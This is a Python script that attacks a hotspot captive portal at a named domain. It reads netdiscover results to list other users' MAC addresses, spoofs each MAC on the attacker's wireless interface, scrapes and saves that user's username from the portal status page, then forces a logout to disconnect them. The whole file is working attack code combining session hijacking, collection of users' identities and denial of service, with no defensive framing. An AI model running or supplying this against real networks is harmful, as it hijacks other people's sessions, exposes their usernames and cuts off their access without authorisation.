#! /usr/bin/python3
import requests
import subprocess
import re
import sys
import time

from collections import defaultdict


TARGET_DOMAIN = "http://mgz.net"
TARGET_URL = f"{TARGET_DOMAIN}/login"
LOGOUT_URL = f"{TARGET_DOMAIN}/logout"
STATUS_URL = f"{TARGET_DOMAIN}/status"

INTERFACE = "wlan0"


def get_live_macs(file_path="netdiscover_result.txt"):
    """Parses a netdiscover output file, filters out duplicate bot/honeypot profiles,

    and returns a clean list of unique, valid MAC addresses.
    """
    mac_to_ips = defaultdict(set)

    try:
        with open(file_path, "r") as f:
            for line in f:
                if (
                    not line.strip()
                    or "MAC Address" in line
                    or "IP Address" in line
                ):
                    continue

                parts = line.split(maxsplit=4)
                if len(parts) >= 2:
                    ip, mac = parts[0], parts[1].lower().strip()
                    mac_to_ips[mac].add(ip)
    except FileNotFoundError:
        print(f"[!] {file_path} not found!")
        return []

    # Return only MACs that are associated with exactly one IP address
    macs = [mac for mac, ips in mac_to_ips.items() if len(ips) == 1]
    return macs

def force_logout(url=LOGOUT_URL):
    params = {"erase-cookie": "True"}
    response = requests.get(url, params)
    
    if response.status_code == 200:
        print("[+] Logout Successfully!")
    else:
        print(f"[!] Logout Failed, Status Code :{response.status_code}")
        

def change_mac(interface=INTERFACE, new_mac="a8:6b:ad:35:04:55"):
    """Changes the MAC address of a specified network interface using the modern 'ip' tool.

    Requires root privileges (sudo).
    """
    try:
        print(f"[*] Bringing {interface} DOWN...")
        subprocess.run(["sudo", "ip", "link", "set", interface, "down"], check=True)

        print(f"[*] Changing MAC address of {interface} to {new_mac}...")
        subprocess.run(
            ["sudo", "ip", "link", "set", interface, "address", new_mac],
            check=True,
        )

        print(f"[*] Bringing {interface} BACK UP...")
        subprocess.run(["sudo", "ip", "link", "set", interface, "up"], check=True)

        print(f"[+] MAC address successfully changed to {new_mac}")
        return True

    except subprocess.CalledProcessError as e:
        print(f"[-] Failed to change MAC address: {e}")
        return False


def save_hotspot_username(url=STATUS_URL, output_file="username.txt"):
    """Fetches the captive portal status page, verifies the connection,

    extracts the username, and saves it to a text file.
    """
    try:
        # 1. Fetch the status webpage
        print("[*] Fetching status...")
        response = requests.get(url, allow_redirects=False, timeout=10)
        
        print(f"[+] Status code: {response.status_code}")

        # 2. Verify response status is 200 OK
        if response.status_code == 302:
            print(
                f"[-] Unauthenticated User, {response.status_code} redirect to login page."
            )
            return False
            
        if response.status_code != 200:
            print(
                f"[-] Server returned unhealthy status code: {response.status_code}"
            )
            return False

        # 3. Match the greeting string: "<h1>Hi, <username>!</h1>"
        match = re.search(r"<h1>Hi,\s*([^!<\s]+)!", response.text)

        if match:
            username = match.group(1)
            print(f"[+] Successfully extracted username: {username}")

            # 4. Save username to the requested target file
            with open(output_file, "w") as f:
                f.write(username + "\n")

            print(f"[+] Saved to {output_file}")
            return True
        else:
            print("[-] Found valid page, but could not parse username pattern.")
            print(response.text)
            return False

    except requests.exceptions.RequestException as e:
        print(f"[-] Connection Error: Could not connect to {url}. Details: {e}")
        return False

def kick_all_out():
    macs = get_live_macs()
    try:
        for mac in macs[:-1]:
            change_mac(INTERFACE, mac)
            print("[*] Sleeping for 5 seconds.")
            time.sleep(5)
            try:
                if save_hotspot_username():
                    force_logout()
            except Exception as e:
                print(f"[!] Fatal Error, skipping {mac}")
                print(f"[!] Attention: {e}")
                continue
    except Exception as e:
        print(f"[!] Unexpected error occured: {e}")
        
if __name__ == "__main__":
    try:
        kick_all_out()
    except KeyboardInterrupt:
        print(f"[*] Goodbye!")
